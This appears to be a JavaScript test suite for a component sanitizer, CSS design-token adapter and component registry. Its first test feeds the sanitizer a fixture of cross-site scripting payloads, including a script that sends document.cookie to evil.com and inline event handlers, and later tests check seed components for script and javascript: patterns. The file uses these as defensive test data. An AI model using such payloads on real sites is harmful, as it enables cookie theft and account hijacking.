#!/usr/bin/env node
/**
 * test-ingestion.mjs: Unit and integration tests for Component Sanitizer and Registry.
 */

import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import {
  sanitizeHtml,
  adaptCssTokens,
  extractHtmlAndCss,
} from '../scripts/lib/component-sanitizer.mjs';

const SCRIPT_DIR = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(SCRIPT_DIR, '..');
const REGISTRY_DIR = path.join(REPO_ROOT, 'scripts', 'data', 'component-registry');
const REGISTRY_FILE = path.join(REGISTRY_DIR, 'registry.json');

console.log('Running Component Sanitizer & Registry test suite...\n');

// 1. Test HTML sanitization against XSS & script injection
{
  const maliciousInput = `
    <div class="user-card" onclick="alert('pwned')" onmouseover="stealCookies()">
      <h3>Card Title</h3>
      <script>fetch('http://evil.com/steal?data=' + document.cookie)</script>
      <script src="https://evil.com/payload.js"></script>
      <iframe src="https://evil.com/embed"></iframe>
      <a href="javascript:alert(1)">Click here</a>
      <a href="https://example.com" target="_blank">Safe link</a>
      <p>Clean text</p>
    </div>
  `;

  const clean = sanitizeHtml(maliciousInput);

  assert.ok(!clean.includes('<script>'), 'Sanitized HTML must not contain <script>');
  assert.ok(!clean.includes('stealCookies'), 'Sanitized HTML must strip inline onmouseover');
  assert.ok(!clean.includes('onclick'), 'Sanitized HTML must strip inline onclick');
  assert.ok(!clean.includes('<iframe'), 'Sanitized HTML must strip <iframe> tags');
  assert.ok(!clean.includes('javascript:'), 'Sanitized HTML must strip javascript: URIs');
  assert.ok(clean.includes('Card Title'), 'Sanitized HTML must preserve valid text content');
  assert.ok(clean.includes('rel="noopener noreferrer"'), 'Sanitized HTML must enforce noopener on target="_blank"');
  console.log('✓ sanitizeHtml removes malicious scripts, tags, inline event handlers, and protocol exploits');
}

// 2. Test CSS token adaptation
{
  const rawCss = `
    .card {
      background: #ffffff;
      color: #111827;
      border: 1px solid #e5e7eb;
      border-radius: 8px;
      font-family: 'Inter', sans-serif;
    }
    .card:hover {
      background: #18181b;
      border-color: #3b82f6;
    }
    .muted {
      color: #71717a;
      border-radius: 9999px;
    }
  `;

  const adapted = adaptCssTokens(rawCss);

  assert.ok(adapted.includes('var(--surface)'), 'Adapted CSS must use var(--surface) for background');
  assert.ok(adapted.includes('var(--text-primary)'), 'Adapted CSS must use var(--text-primary) for dark text');
  assert.ok(adapted.includes('var(--text-muted)'), 'Adapted CSS must use var(--text-muted) for gray text');
  assert.ok(adapted.includes('var(--border)'), 'Adapted CSS must use var(--border) for neutral borders');
  assert.ok(adapted.includes('var(--radius-md'), 'Adapted CSS must map 8px to var(--radius-md)');
  assert.ok(adapted.includes('var(--radius-full'), 'Adapted CSS must map 9999px to var(--radius-full)');
  assert.ok(adapted.includes('var(--font-sans)'), 'Adapted CSS must normalize font-family to var(--font-sans)');
  console.log('✓ adaptCssTokens normalizes hardcoded hex colors, radii, and fonts to design tokens');
}

// 3. Test combined snippet extraction
{
  const combinedSnippet = `
    <style>
      .hero-box {
        background: #09090b;
        color: #ffffff;
      }
    </style>
    <div class="hero-box">
      <h2>Hero Section</h2>
    </div>
  `;

  const { html, css } = extractHtmlAndCss(combinedSnippet);

  assert.ok(!html.includes('<style>'), 'Extracted HTML must have style tags removed');
  assert.ok(html.includes('Hero Section'), 'Extracted HTML must retain markup structure');
  assert.ok(css.includes('var(--canvas)'), 'Extracted CSS must have tokens adapted');
  assert.ok(css.includes('.hero-box'), 'Extracted CSS must retain selectors');
  console.log('✓ extractHtmlAndCss cleanly separates and sanitizes inline styles and markup');
}

// 4. Test Registry Manifest and Seed Component Integrity
{
  assert.ok(fs.existsSync(REGISTRY_FILE), `Registry manifest file must exist at ${REGISTRY_FILE}`);
  const manifestRaw = fs.readFileSync(REGISTRY_FILE, 'utf-8');
  const manifest = JSON.parse(manifestRaw);

  assert.ok(Array.isArray(manifest.components), 'Registry manifest must contain a components array');
  assert.ok(manifest.components.length >= 6, `Registry must contain at least 6 components, found ${manifest.components.length}`);

  for (const comp of manifest.components) {
    assert.ok(comp.id, 'Component must have an id');
    assert.ok(comp.name, 'Component must have a name');
    assert.ok(comp.category, 'Component must have a category');
    assert.ok(comp.archetype, 'Component must have an archetype');
    assert.ok(Array.isArray(comp.tags), 'Component must have tags array');
    assert.ok(comp.path, 'Component must have a relative path');

    const fullComponentPath = path.join(REGISTRY_DIR, comp.path);
    assert.ok(fs.existsSync(fullComponentPath), `Component file must exist at ${fullComponentPath}`);

    const compData = JSON.parse(fs.readFileSync(fullComponentPath, 'utf-8'));
    assert.equal(compData.id, comp.id, `Component file ID must match manifest ID for ${comp.id}`);
    assert.ok(compData.html && compData.html.length > 20, `Component HTML must be non-empty for ${comp.id}`);
    assert.ok(compData.css && compData.css.length > 20, `Component CSS must be non-empty for ${comp.id}`);

    // Verify seed components are 100% clean of dangerous patterns
    assert.ok(!compData.html.includes('<script'), `Seed component ${comp.id} must not contain <script`);
    assert.ok(!compData.html.includes('onclick'), `Seed component ${comp.id} must not contain onclick`);
    assert.ok(!compData.html.includes('javascript:'), `Seed component ${comp.id} must not contain javascript:`);
  }

  console.log(`✓ registry.json correctly indexes ${manifest.components.length} valid, sanitized seed components`);
}

console.log('\n✓ All Component Ingestion and Registry tests passed successfully!\n');
